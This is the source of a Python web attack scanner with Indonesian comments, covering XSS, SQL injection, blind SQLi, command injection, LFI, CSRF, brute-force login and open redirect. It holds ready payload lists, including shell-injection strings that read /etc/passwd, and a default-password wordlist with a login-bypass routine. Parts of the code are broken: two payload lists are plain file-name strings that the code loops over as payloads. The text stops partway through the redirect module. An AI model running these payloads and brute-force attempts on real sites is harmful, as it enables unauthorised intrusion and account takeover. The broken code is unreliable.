#!/usr/bin/env python3
"""
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \  | \ | |
  \ V /   | | | || |   \___ \| |     / _ \ |  \| |
   | |    | |_| || |___ ___) | |___ / ___ \| |\  |
   |_|     \___/ |_____|____/ \____/_/   \_|_| \_|

  Web Vulnerability Scanner v2.0 — by VulScan
  Untuk keperluan edukasi & pengujian legal saja.

Penggunaan:
  python vulscan.py -url <URL> -all
  python vulscan.py -url <URL> -xss -sql -cmdi
  python vulscan.py -url <URL> -brute -lfi -csrf

Modul tersedia:
  -all        Jalankan semua modul
  -xss        XSS Reflected + DOM + Stored
  -sql        SQL Injection (error-based + admin bypass)
  -sqliblind  SQL Injection Blind (time-based)
  -cmdi       Command Injection
  -lfi        Local File Inclusion
  -csrf       CSRF Detection
  -brute      Brute Force Login
  -redirect   Open HTTP Redirect
  -session    Weak Session IDs
  -csp        CSP Header Analysis
  -upload     File Upload Vulnerability
"""

import argparse
import sys
import re
import time
import uuid
import urllib.parse
from typing import Optional

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Missing dependencies. Install:")
    print("    pip install requests beautifulsoup4")
    sys.exit(1)

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ═══════════════════════════════════════════════════════
#  WARNA & TAMPILAN
# ═══════════════════════════════════════════════════════

R  = "\033[91m"
G  = "\033[92m"
Y  = "\033[93m"
C  = "\033[96m"
W  = "\033[97m"
B  = "\033[1m"
RS = "\033[0m"

VULN = f"{R}{B}[VULN]{RS}"
SAFE = f"{G}[SAFE]{RS}"
INFO = f"{C}[INFO]{RS}"
WARN = f"{Y}[WARN]{RS}"
TRY  = f"{Y}[...]{RS}"

def banner():
    print(f"""
{C}{B}
 __   __   _   _  _     ____   ____    _    _   _
 \ \ / /  | | | || |   / ___| / ___|  / \\  | \\ | |
  \\ V /   | | | || |   \\___ \\| |     / _ \\ |  \\| |
   | |    | |_| || |___ ___) | |___ / ___ \\| |\\  |
   |_|     \\___/ |_____|____/ \\____/_/   \\_|_| \\_|
{RS}
  {W}{B}Web Vulnerability Scanner v2.0{RS}
  {Y}Prinsip: Selalu bandingkan baseline — tidak ada false positive{RS}
  {Y}Hanya untuk sistem yang Anda miliki / izinkan{RS}
  {'─'*54}""")

def section(title: str):
    pad = max(0, 52 - len(title))
    print(f"\n{C}{B}┌{'─'*54}┐")
    print(f"│  {title}{' '*pad}│")
    print(f"└{'─'*54}┘{RS}")

def result_row(status: str, detail: str):
    print(f"  {status} {detail}")

# ═══════════════════════════════════════════════════════
#  HTTP HELPERS
# ═══════════════════════════════════════════════════════

SESSION = requests.Session()
SESSION.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                  "AppleWebKit/537.36 (KHTML, like Gecko) "
                  "Chrome/120.0.0.0 Safari/537.36"
})
TIMEOUT = 10

def get(url: str, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.get(url, timeout=TIMEOUT, verify=False,
                           allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def post(url: str, data: dict, **kw) -> Optional[requests.Response]:
    try:
        return SESSION.post(url, data=data, timeout=TIMEOUT, verify=False,
                            allow_redirects=kw.get("follow", True))
    except Exception:
        return None

def get_timed(url: str) -> tuple:
    try:
        t = time.time()
        r = SESSION.get(url, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def post_timed(url: str, data: dict) -> tuple:
    try:
        t = time.time()
        r = SESSION.post(url, data=data, timeout=20, verify=False, allow_redirects=True)
        return r, time.time() - t
    except Exception:
        return None, 0.0

def extract_forms(html_text: str, base_url: str) -> list:
    soup = BeautifulSoup(html_text, "html.parser")
    forms = []
    for form in soup.find_all("form"):
        action = form.get("action", "")
        method = form.get("method", "get").lower()
        inputs = []
        for inp in form.find_all(["input", "textarea", "select"]):
            inputs.append({
                "type":  inp.get("type", "text").lower(),
                "name":  inp.get("name", ""),
                "value": inp.get("value", ""),
            })
        inputs = [i for i in inputs if i["name"]]
        p = urllib.parse.urlparse(base_url)
        if action.startswith("http"):
            form_url = action
        elif action.startswith("/"):
            form_url = f"{p.scheme}://{p.netloc}{action}"
        elif action in ("", "#"):
            form_url = base_url
        else:
            form_url = base_url.rstrip("/") + "/" + action
        forms.append({"url": form_url, "method": method, "inputs": inputs})
    return forms

def inject_param(base_url: str, param: str, value: str) -> str:
    p = urllib.parse.urlparse(base_url)
    qs = urllib.parse.parse_qs(p.query, keep_blank_values=True)
    qs[param] = [value]
    return urllib.parse.urlunparse(p._replace(query=urllib.parse.urlencode(qs, doseq=True)))

def fill_form(form: dict, payload: str) -> dict:
    data = {}
    for i in form["inputs"]:
        t, n = i["type"], i["name"]
        if t in ("submit", "button", "reset", "image"):
            continue
        if t in ("text", "search", "email", "url", "textarea", "number", ""):
            data[n] = payload
        elif t == "hidden":
            data[n] = i["value"] or "1"
        else:
            data[n] = i["value"] or "test"
    return data

def fill_form_normal(form: dict) -> dict:
    """Isi form dengan nilai normal untuk mendapat baseline."""
    data = {}
    for i in form["inputs"]:
        t, n = i["type"], i["name"]
        if t in ("submit", "button", "reset", "image"):
            continue
        if t in ("text", "search", "email", "url", "textarea", "number", ""):
            data[n] = "test"
        elif t == "hidden":
            data[n] = i["value"] or "1"
        else:
            data[n] = i["value"] or "test"
    return data

def send_form(form: dict, data: dict, follow: bool = True) -> Optional[requests.Response]:
    if form["method"] == "post":
        return post(form["url"], data, follow=follow)
    qs = urllib.parse.urlencode(data)
    sep = "&" if "?" in form["url"] else "?"
    return get(form["url"] + sep + qs, follow=follow)

# ═══════════════════════════════════════════════════════
#  BASELINE COMPARISON HELPERS
#  Prinsip utama: indikator harus ada di response injected
#  DAN tidak ada di baseline → baru VULN nyata
# ═══════════════════════════════════════════════════════

def indicator_new_in_response(pattern: re.Pattern, baseline: str, injected: str) -> bool:
    """
    Kembalikan True hanya jika:
    - Pola ditemukan di response yang sudah di-inject
    - Pola TIDAK ada di baseline (artinya payload yang menyebabkannya)
    """
    if not pattern.search(injected):
        return False
    if pattern.search(baseline):
        return False  # Sudah ada sebelum inject → bukan dari payload
    return True

def content_changed(baseline: str, injected: str, min_diff: int = 30) -> bool:
    """Cek apakah isi response berubah signifikan."""
    return abs(len(injected) - len(baseline)) >= min_diff

# ═══════════════════════════════════════════════════════
#  SHARED RESULTS
# ═══════════════════════════════════════════════════════

RESULTS: dict = {}

def add_vuln(module: str, detail: str):
    RESULTS.setdefault(module, []).append(detail)

# ═══════════════════════════════════════════════════════
#  MODUL 1 — XSS (Reflected + DOM + Stored)
# ═══════════════════════════════════════════════════════

XSS_PROBES = [
    {
        "payload": "<script>alert('XSS')</script>",
        "check": lambda s: any(
            t.string and "alert" in t.string for t in s.find_all("script")
        ),
    },
    {
        "payload": "<img src=x onerror=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("img")
        ),
    },
    {
        "payload": "<svg onload=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onload") or "") for t in s.find_all("svg")
        ),
    },
    {
        "payload": "<details open ontoggle=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("ontoggle") or "") for t in s.find_all("details")
        ),
    },
    {
        "payload": "<input autofocus onfocus=alert('XSS')>",
        "check": lambda s: any(
            "alert" in (t.get("onfocus") or "") for t in s.find_all("input")
        ),
    },
    {
        "payload": "<iframe src=javascript:alert('XSS')>",
        "check": lambda s: any(
            "javascript:alert" in (t.get("src") or "") for t in s.find_all("iframe")
        ),
    },
    {
        "payload": "<video><source onerror=alert('XSS')></video>",
        "check": lambda s: any(
            "alert" in (t.get("onerror") or "") for t in s.find_all("source")
        ),
    },
    {
        "payload": "<marquee onstart=alert('XSS')>x</marquee>",
        "check": lambda s: any(
            "alert" in (t.get("onstart") or "") for t in s.find_all("marquee")
        ),
    },
    {
        "payload": "<body onload=alert('XSS')>",
        "check": lambda s: bool(
            s.body and "alert" in (s.body.get("onload") or "")
        ),
    },
    {
        "payload": "<math><mtext></table></math><script>alert('XSS')</script>",
        "check": lambda s: any(
            t.string and "alert" in t.string for t in s.find_all("script")
        ),
    },
]

DOM_XSS_SINKS = [
    r"document\.write\s*\(",
    r"innerHTML\s*=",
    r"outerHTML\s*=",
    r"eval\s*\(",
    r"setTimeout\s*\(",
    r"setInterval\s*\(",
    r"location\.href\s*=",
    r"document\.location\s*=",
]

DOM_XSS_SOURCES = [
    r"location\.hash",
    r"location\.search",
    r"location\.href",
    r"document\.URL",
    r"document\.referrer",
]

def _xss_executable(injected: str, probe: dict, baseline: str = "") -> bool:
    """
    XSS terkonfirmasi hanya jika:
    1. Payload muncul verbatim di response (tidak di-escape server)
    2. Payload tidak ada di baseline (bukan konten asli halaman)
    3. BeautifulSoup parse elemen executable di DOM
    """
    payload = probe["payload"]
    if payload not in injected:
        return False
    if baseline and payload in baseline:
        return False  # Sudah ada sebelum injeksi → false positive
    try:
        return probe["check"](BeautifulSoup(injected, "html.parser"))
    except Exception:
        return False

def scan_xss(target_url: str):
    section("XSS — Reflected + DOM + Stored")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung ke target")
        return
    baseline_text = baseline_resp.text

    # ── 1. Reflected XSS via URL params ─────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL parameter(s) — Reflected XSS...")
        for param in params:
            vuln_found = False
            for probe in XSS_PROBES:
                r = get(inject_param(target_url, param, probe["payload"]))
                if r and _xss_executable(r.text, probe, baseline_text):
                    detail = f"Reflected XSS | param='{param}' | payload executable: {probe['payload'][:50]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada XSS (response sama / payload di-escape)")
    else:
        result_row(INFO, "Tidak ada URL parameter — lanjut ke form scan")

    # ── 2. Reflected XSS via Forms ───────────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Reflected XSS...")
        for idx, form in enumerate(text_forms):
            # Ambil baseline form (submit dengan nilai normal)
            norm_data = fill_form_normal(form)
            form_baseline = send_form(form, norm_data)
            form_base_text = form_baseline.text if form_baseline else ""

            vuln_found = False
            for probe in XSS_PROBES:
                data = fill_form(form, probe["payload"])
                if not data:
                    continue
                r = send_form(form, data)
                if r and _xss_executable(r.text, probe, form_base_text):
                    detail = f"Reflected XSS | form #{idx+1} ({form['url']}) | payload: {probe['payload'][:48]}"
                    add_vuln("XSS", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada XSS (response sama / payload di-escape)")

    # ── 3. DOM XSS (static analysis source+sink) ────────────────────────────
    print(f"  {INFO} Analisis DOM XSS sources & sinks dalam JavaScript...")
    scripts = BeautifulSoup(baseline_text, "html.parser").find_all("script")
    js_code = " ".join(s.string or "" for s in scripts)
    dom_sources = [s for s in DOM_XSS_SOURCES if re.search(s, js_code)]
    dom_sinks   = [s for s in DOM_XSS_SINKS   if re.search(s, js_code)]
    if dom_sources and dom_sinks:
        detail = f"DOM XSS — source: {dom_sources[0]} langsung ke sink: {dom_sinks[0]}"
        add_vuln("XSS", detail)
        result_row(VULN, detail)
        found_any = True
    elif dom_sources or dom_sinks:
        result_row(WARN, f"DOM XSS parsial — hanya {'source' if dom_sources else 'sink'} terdeteksi, verifikasi manual")
    else:
        result_row(SAFE, "DOM XSS — tidak ada source+sink berbahaya di JavaScript")

    # ── 4. Stored XSS ────────────────────────────────────────────────────────
    if text_forms:
        print(f"  {INFO} Testing Stored XSS — kirim payload unik, reload, cek persistensi...")
        marker = f"VULSCAN{uuid.uuid4().hex[:8]}"
        stored_payload = f"<script>alert('{marker}')</script>"
        probe_stored = {
            "payload": stored_payload,
            "check": lambda s, m=marker: any(
                t.string and m in t.string for t in s.find_all("script")
            ),
        }
        for idx, form in enumerate(text_forms):
            data = fill_form(form, stored_payload)
            if not data:
                continue
            send_form(form, data)
            r2 = get(form["url"])
            if r2 and stored_payload in r2.text:
                try:
                    if probe_stored["check"](BeautifulSoup(r2.text, "html.parser")):
                        detail = f"Stored XSS | form #{idx+1} ({form['url']}) — payload persist & executable di DOM!"
                        add_vuln("XSS", detail)
                        result_row(VULN, detail)
                        found_any = True
                        continue
                except Exception:
                    pass
            result_row(SAFE, f"Form #{idx+1} — Stored XSS tidak terdeteksi (payload tidak persist)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan XSS (Reflected / DOM / Stored)")

# ═══════════════════════════════════════════════════════
#  MODUL 2 — SQL INJECTION (Error-based + Admin Bypass)
# ═══════════════════════════════════════════════════════

SQL_BYPASS_PAYLOADS = "SQL.txt"

SQL_ERROR_RE = re.compile(
    r"sql syntax|mysql_fetch|mysql_num_rows|ORA-\d+|SQLSTATE|"
    r"Unclosed quotation mark|quoted string not properly terminated|"
    r"PostgreSQL.*ERROR|Warning.*mysql|valid MySQL result|"
    r"mssql_query|SQLite3::query|sqlite_query|pg_query|"
    r"Column count doesn't match|SELECT statements have a different number",
    re.IGNORECASE,
)

SQL_ERROR_PROBES = ["'", "''", "' OR '1'='1", "1 UNION SELECT NULL--"]

def _is_logged_in(r: requests.Response, login_url: str) -> bool:
    soup    = BeautifulSoup(r.text, "html.parser")
    text_lo = r.text.lower()
    url_lo  = r.url.lower()
    orig_lo = login_url.lower().rstrip("/")

    if soup.find("input", {"type": "password"}):
        return False
    if url_lo.rstrip("/") == orig_lo:
        return False
    if any(k in url_lo for k in ("login", "signin", "sign-in", "auth")):
        return False

    signals = [
        bool(soup.find("a", string=re.compile(r"logout|log out|sign out|keluar", re.I))),
        bool(soup.find(attrs={"href": re.compile(r"logout|signout|sign-out", re.I)})),
        any(k in url_lo for k in ("dashboard", "panel", "admin", "welcome", "home", "profile")),
        bool(re.search(r"welcome|selamat datang|logged in|dashboard", text_lo)),
    ]
    return any(signals)

def scan_sqli(target_url: str):
    section("SQL Injection — Error-based & Admin Bypass")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    # ── 1. Error-based via URL params ────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — SQL error-based (dengan baseline)...")
        for param in params:
            # Baseline per-param: inject nilai normal dulu
            param_baseline = get(inject_param(target_url, param, "normal_test_value"))
            param_base_text = param_baseline.text if param_baseline else baseline_text

            vuln_found = False
            for payload in SQL_ERROR_PROBES:
                r = get(inject_param(target_url, param, payload))
                if r and indicator_new_in_response(SQL_ERROR_RE, param_base_text, r.text):
                    detail = f"SQL error-based | param='{param}' | payload: {payload!r}"
                    add_vuln("SQLi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada SQL error baru (response sama dengan baseline)")

    # ── 2. Admin Bypass via Login Form ───────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if login_forms:
        print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba {len(SQL_BYPASS_PAYLOADS)} admin bypass payload...")
        for fi, form in enumerate(login_forms):
            ufs = [i for i in form["inputs"] if i["type"] in ("text", "email", "") and i["name"]]
            pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
            if not ufs or not pfs:
                continue
            uf = ufs[0]["name"]
            pf = pfs[0]["name"]

            for idx, (u, p) in enumerate(SQL_BYPASS_PAYLOADS, 1):
                print(f"  {TRY} [{idx:02d}/{len(SQL_BYPASS_PAYLOADS)}] user={u[:22]!r:<25} pass={p[:15]!r}", end="\r")
                data = {}
                for inp in form["inputs"]:
                    t, n = inp["type"], inp["name"]
                    if t in ("submit", "button", "reset", "image"):
                        continue
                    if n == uf:
                        data[n] = u
                    elif n == pf:
                        data[n] = p
                    elif t == "hidden":
                        data[n] = inp["value"] or "1"
                    else:
                        data[n] = inp["value"] or "test"
                r = send_form(form, data)
                if r and _is_logged_in(r, form["url"]):
                    detail = (f"Admin BYPASS BERHASIL | form #{fi+1}\n"
                              f"           user={u!r} | pass={p!r}\n"
                              f"           Redirect ke → {r.url}")
                    add_vuln("SQLi", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    break
            else:
                print(f"\n  {SAFE} Form #{fi+1} — semua {len(SQL_BYPASS_PAYLOADS)} payload bypass gagal (tidak bisa masuk)")
    else:
        result_row(INFO, "Tidak ada login form di halaman ini")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan SQL Injection / admin bypass")

# ═══════════════════════════════════════════════════════
#  MODUL 3 — SQL INJECTION BLIND (Time-based)
# ═══════════════════════════════════════════════════════

SQLI_BLIND_PAYLOADS = [
    "' AND SLEEP(4)-- -",
    "' AND SLEEP(4)#",
    "1' AND SLEEP(4)-- -",
    "\" AND SLEEP(4)-- -",
    "' AND (SELECT * FROM (SELECT(SLEEP(4)))a)-- -",
    "'; WAITFOR DELAY '0:0:4'--",
    "1; WAITFOR DELAY '0:0:4'--",
    "' OR SLEEP(4)-- -",
    "1 AND SLEEP(4)-- -",
]

def _measure_baseline_time(url: str, runs: int = 3) -> float:
    """Ukur rata-rata waktu response asli (tanpa payload)."""
    times = []
    for _ in range(runs):
        _, t = get_timed(url)
        if t > 0:
            times.append(t)
    return (sum(times) / len(times)) if times else 1.0

def scan_sqliblind(target_url: str):
    section("SQL Injection Blind — Time-based")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    # ── 1. URL params ─────────────────────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — Blind SQLi (ukur baseline dulu)...")
        for param in params:
            # Ukur baseline waktu untuk param ini
            print(f"  {TRY} Mengukur baseline waktu untuk param '{param}'...", end="\r")
            base_url_normal = inject_param(target_url, param, "normalvalue")
            avg_base = _measure_baseline_time(base_url_normal, runs=2)
            # Threshold: 2x baseline + 1.5 detik minimum gap, minimal 3 detik
            threshold = max(avg_base * 2 + 1.5, 3.0)
            print(f"  {INFO} Param '{param}' — baseline avg={avg_base:.2f}s, threshold={threshold:.2f}s")

            vuln_found = False
            for payload in SQLI_BLIND_PAYLOADS:
                print(f"  {TRY} Param='{param}' payload={payload[:35]!r}", end="\r")
                r, elapsed = get_timed(inject_param(target_url, param, payload))
                if elapsed >= threshold:
                    detail = f"Blind SQLi | param='{param}' | delay={elapsed:.2f}s (baseline={avg_base:.2f}s) | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    print(f"\n  {VULN} {detail}")
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                print(f"\r  {SAFE} Param '{param}' — tidak ada delay signifikan (max delay <= threshold)    ")

    # ── 2. Forms ──────────────────────────────────────────────────────────────
    forms = extract_forms(baseline_resp.text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Blind SQLi...")
        for idx, form in enumerate(text_forms):
            # Ukur baseline waktu form
            norm_data = fill_form_normal(form)
            if form["method"] == "post":
                _, avg_base = post_timed(form["url"], norm_data)
            else:
                qs = urllib.parse.urlencode(norm_data)
                sep = "&" if "?" in form["url"] else "?"
                _, avg_base = get_timed(form["url"] + sep + qs)
            threshold = max(avg_base * 2 + 1.5, 3.0)

            vuln_found = False
            for payload in SQLI_BLIND_PAYLOADS[:5]:
                data = fill_form(form, payload)
                if not data:
                    continue
                if form["method"] == "post":
                    r, elapsed = post_timed(form["url"], data)
                else:
                    qs = urllib.parse.urlencode(data)
                    sep = "&" if "?" in form["url"] else "?"
                    r, elapsed = get_timed(form["url"] + sep + qs)
                if elapsed >= threshold:
                    detail = f"Blind SQLi | form #{idx+1} | delay={elapsed:.2f}s (baseline={avg_base:.2f}s) | payload: {payload}"
                    add_vuln("SQLiBlind", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada delay signifikan")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Blind SQL Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 4 — COMMAND INJECTION
# ═══════════════════════════════════════════════════════

CMDI_PAYLOADS = [
    "; id",           "| id",           "&& id",
    "`id`",           "$(id)",          "; whoami",
    "| whoami",       "&& whoami",      "; cat /etc/passwd",
    "| cat /etc/passwd", "; ls -la",   "| ls -la",
    "\nid\n",         "%0aid",          "& whoami",
    "& ipconfig",     "| ipconfig",     "& dir",
]

CMDI_DETECT = re.compile(
    r"uid=\d+|root:|www-data|daemon:|bin:|nobody:|"
    r"Windows IP|Volume in drive|Directory of|"
    r"total \d+|drwx|\.bashrc|/home/|/usr/|/var/",
    re.IGNORECASE,
)

def scan_cmdi(target_url: str):
    section("Command Injection")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    # ── URL params ────────────────────────────────────────────────────────────
    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if params:
        print(f"  {INFO} Testing {len(params)} URL param(s) — Command Injection (dengan baseline)...")
        for param in params:
            param_baseline = get(inject_param(target_url, param, "normal"))
            param_base_text = param_baseline.text if param_baseline else baseline_text

            vuln_found = False
            for payload in CMDI_PAYLOADS:
                r = get(inject_param(target_url, param, payload))
                if r and indicator_new_in_response(CMDI_DETECT, param_base_text, r.text):
                    detail = f"Command Injection | param='{param}' | payload: {payload!r} | output sistem terdeteksi!"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Param '{param}' — tidak ada output command (response sama dengan baseline)")

    # ── Forms ─────────────────────────────────────────────────────────────────
    forms = extract_forms(baseline_text, target_url)
    text_forms = [f for f in forms if not any(i["type"] == "password" for i in f["inputs"])]
    if text_forms:
        print(f"  {INFO} Testing {len(text_forms)} form(s) — Command Injection...")
        for idx, form in enumerate(text_forms):
            norm_data = fill_form_normal(form)
            form_baseline = send_form(form, norm_data)
            form_base_text = form_baseline.text if form_baseline else ""

            vuln_found = False
            for payload in CMDI_PAYLOADS:
                data = fill_form(form, payload)
                if not data:
                    continue
                r = send_form(form, data)
                if r and indicator_new_in_response(CMDI_DETECT, form_base_text, r.text):
                    detail = f"Command Injection | form #{idx+1} ({form['url']}) | payload: {payload!r}"
                    add_vuln("CMDi", detail)
                    result_row(VULN, detail)
                    found_any = True
                    vuln_found = True
                    break
            if not vuln_found:
                result_row(SAFE, f"Form #{idx+1} — tidak ada output command (response sama dengan baseline)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan Command Injection")

# ═══════════════════════════════════════════════════════
#  MODUL 5 — LOCAL FILE INCLUSION (LFI)
# ═══════════════════════════════════════════════════════

LFI_PAYLOADS = "LFI.txt"

LFI_DETECT = re.compile(
    r"root:x:0:0|nobody:x:|daemon:x:|/bin/bash|/bin/sh|"
    r"\[fonts\]|localhost\s|127\.0\.0\.1|adm:x:|lp:x:",
    re.IGNORECASE,
)

def scan_lfi(target_url: str):
    section("Local File Inclusion (LFI)")
    found_any = False

    baseline_resp = get(target_url)
    if baseline_resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return
    baseline_text = baseline_resp.text

    params = urllib.parse.parse_qs(urllib.parse.urlparse(target_url).query)
    if not params:
        result_row(INFO, "Tidak ada URL parameter. LFI butuh param seperti ?page=X atau ?file=X")
        return

    print(f"  {INFO} Testing {len(params)} URL param(s) dengan {len(LFI_PAYLOADS)} payload LFI (dengan baseline)...")
    for param in params:
        # Baseline per param
        param_baseline = get(inject_param(target_url, param, "normal"))
        param_base_text = param_baseline.text if param_baseline else baseline_text

        vuln_found = False
        for payload in LFI_PAYLOADS:
            r = get(inject_param(target_url, param, payload))
            if r and indicator_new_in_response(LFI_DETECT, param_base_text, r.text):
                detail = f"LFI | param='{param}' | payload: {payload} | isi file sistem terbaca!"
                add_vuln("LFI", detail)
                result_row(VULN, detail)
                found_any = True
                vuln_found = True
                break
        if not vuln_found:
            result_row(SAFE, f"Param '{param}' — tidak rentan LFI (isi file tidak muncul di response)")

    if not found_any:
        result_row(SAFE, "Tidak ditemukan LFI")

# ═══════════════════════════════════════════════════════
#  MODUL 6 — CSRF DETECTION
# ═══════════════════════════════════════════════════════

CSRF_TOKEN_RE = re.compile(
    r"csrf|token|nonce|_wpnonce|authenticity_token|__requestverificationtoken",
    re.IGNORECASE,
)

def scan_csrf(target_url: str):
    section("CSRF — Cross-Site Request Forgery")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    if not forms:
        result_row(INFO, "Tidak ada form ditemukan di halaman ini"); return

    print(f"  {INFO} Memeriksa {len(forms)} form untuk CSRF protection...")
    for i, form in enumerate(forms):
        state_changing = form["method"] == "post"
        has_csrf_token = any(
            CSRF_TOKEN_RE.search(inp["name"]) or CSRF_TOKEN_RE.search(inp.get("value", ""))
            for inp in form["inputs"]
        )
        samesite_ok = any(
            hasattr(c, "get_nonstandard_attr") and
            c.get_nonstandard_attr("SameSite", "").lower() in ("strict", "lax")
            for c in SESSION.cookies
        )
        method_label = f"[{form['method'].upper()}]"

        if state_changing and not has_csrf_token and not samesite_ok:
            detail = f"CSRF | Form #{i+1} {method_label} {form['url']} — tidak ada CSRF token!"
            add_vuln("CSRF", detail)
            result_row(VULN, detail)
            found_any = True
        elif has_csrf_token:
            result_row(SAFE, f"Form #{i+1} {method_label} — CSRF token ditemukan di field hidden")
        else:
            result_row(INFO, f"Form #{i+1} {method_label} — GET form, risiko CSRF rendah")

    if not found_any:
        result_row(SAFE, "Semua form POST memiliki CSRF protection")

# ═══════════════════════════════════════════════════════
#  MODUL 7 — BRUTE FORCE LOGIN
# ═══════════════════════════════════════════════════════

BRUTE_WORDLIST = [
    ("admin",         "admin"),
    ("admin",         "password"),
    ("admin",         "123456"),
    ("admin",         "admin123"),
    ("admin",         "password123"),
    ("admin",         "12345678"),
    ("admin",         "qwerty"),
    ("admin",         "letmein"),
    ("root",          "root"),
    ("root",          "toor"),
    ("root",          "password"),
    ("test",          "test"),
    ("user",          "user"),
    ("user",          "password"),
    ("guest",         "guest"),
    ("admin",         ""),
    ("",              ""),
    ("administrator", "administrator"),
    ("administrator", "password"),
    ("administrator", "admin"),
]

def scan_brute(target_url: str):
    section("Brute Force — Login Form")
    found_any = False

    resp = get(target_url)
    if resp is None:
        result_row(WARN, "Tidak bisa terhubung"); return

    forms = extract_forms(resp.text, target_url)
    login_forms = [f for f in forms if any(i["type"] == "password" for i in f["inputs"])]

    if not login_forms:
        result_row(INFO, "Tidak ada login form (field password) ditemukan"); return

    print(f"  {INFO} Ditemukan {len(login_forms)} login form — mencoba {len(BRUTE_WORDLIST)} kombinasi...")
    for fi, form in enumerate(login_forms):
        ufs = [i for i in form["inputs"] if i["type"] in ("text", "email", "") and i["name"]]
        pfs = [i for i in form["inputs"] if i["type"] == "password" and i["name"]]
        if not ufs or not pfs:
            continue
        uf = ufs[0]["name"]
        pf = pfs[0]["name"]

        for idx, (user, passwd) in enumerate(BRUTE_WORDLIST, 1):
            print(f"  {TRY} [{idx:02d}/{len(BRUTE_WORDLIST)}] {user!r:<20} / {passwd!r}", end="\r")
            data = {}
            for inp in form["inputs"]:
                t, n = inp["type"], inp["name"]
                if t in ("submit", "button", "reset", "image"):
                    continue
                if n == uf:
                    data[n] = user
                elif n == pf:
                    data[n] = passwd
                elif t == "hidden":
                    data[n] = inp["value"] or "1"
                else:
                    data[n] = inp["value"] or "test"
            r = send_form(form, data)
            if r and _is_logged_in(r, form["url"]):
                detail = f"Brute Force BERHASIL | user={user!r} | pass={passwd!r} | redirect ke {r.url}"
                add_vuln("BruteForce", detail)
                print(f"\n  {VULN} {detail}")
                found_any = True
                break
        else:
            print(f"\n  {SAFE} Form #{fi+1} — semua {len(BRUTE_WORDLIST)} kombinasi gagal (tidak ada yang masuk)")

    if not found_any:
        result_row(SAFE, "Tidak ada kredensial yang berhasil")

# ═══════════════════════════════════════════════════════
#  MODUL 8 — OPEN HTTP REDIRECT
# ═══════════════════════════════════════════════════════

REDIRECT_PARAMS = [
    "url", "redirect", "redirect_url", "return", "return_url",
    "next", "next_url", "goto", "dest", "destination", "link",
    "target", "rurl", "r", "u", "forward", "ref",
]
REDIRECT_PAYLOADS = [
    "https://fuzioncraft.itch.io/",
    "//fuzioncraft.itch.io",
    "///fuzioncraft.itch.io",
    "//fuzioncraft.itch.io/%2f..",
    "%2F%2Ffuzioncraft.itch.io",
]

def scan_redirect(target_url: str):
    section("Open HTTP Redirect")
    found_any = False
    base_parsed = urllib.parse.urlparse(target_url)
    base_domain = base_parsed.netloc.lower()

    params = urllib.parse.parse_qs(base_parsed.query)
    redirect_candidates = list({
        p for p in list(params.keys()) + REDIRECT_PARAMS
    })

    print(f"  {INFO} Testing {len(redirect_candidates)} parameter redirect potensial...")
    tested = set()
    for param in redirect_candidates:
        if param in tested:
            continue
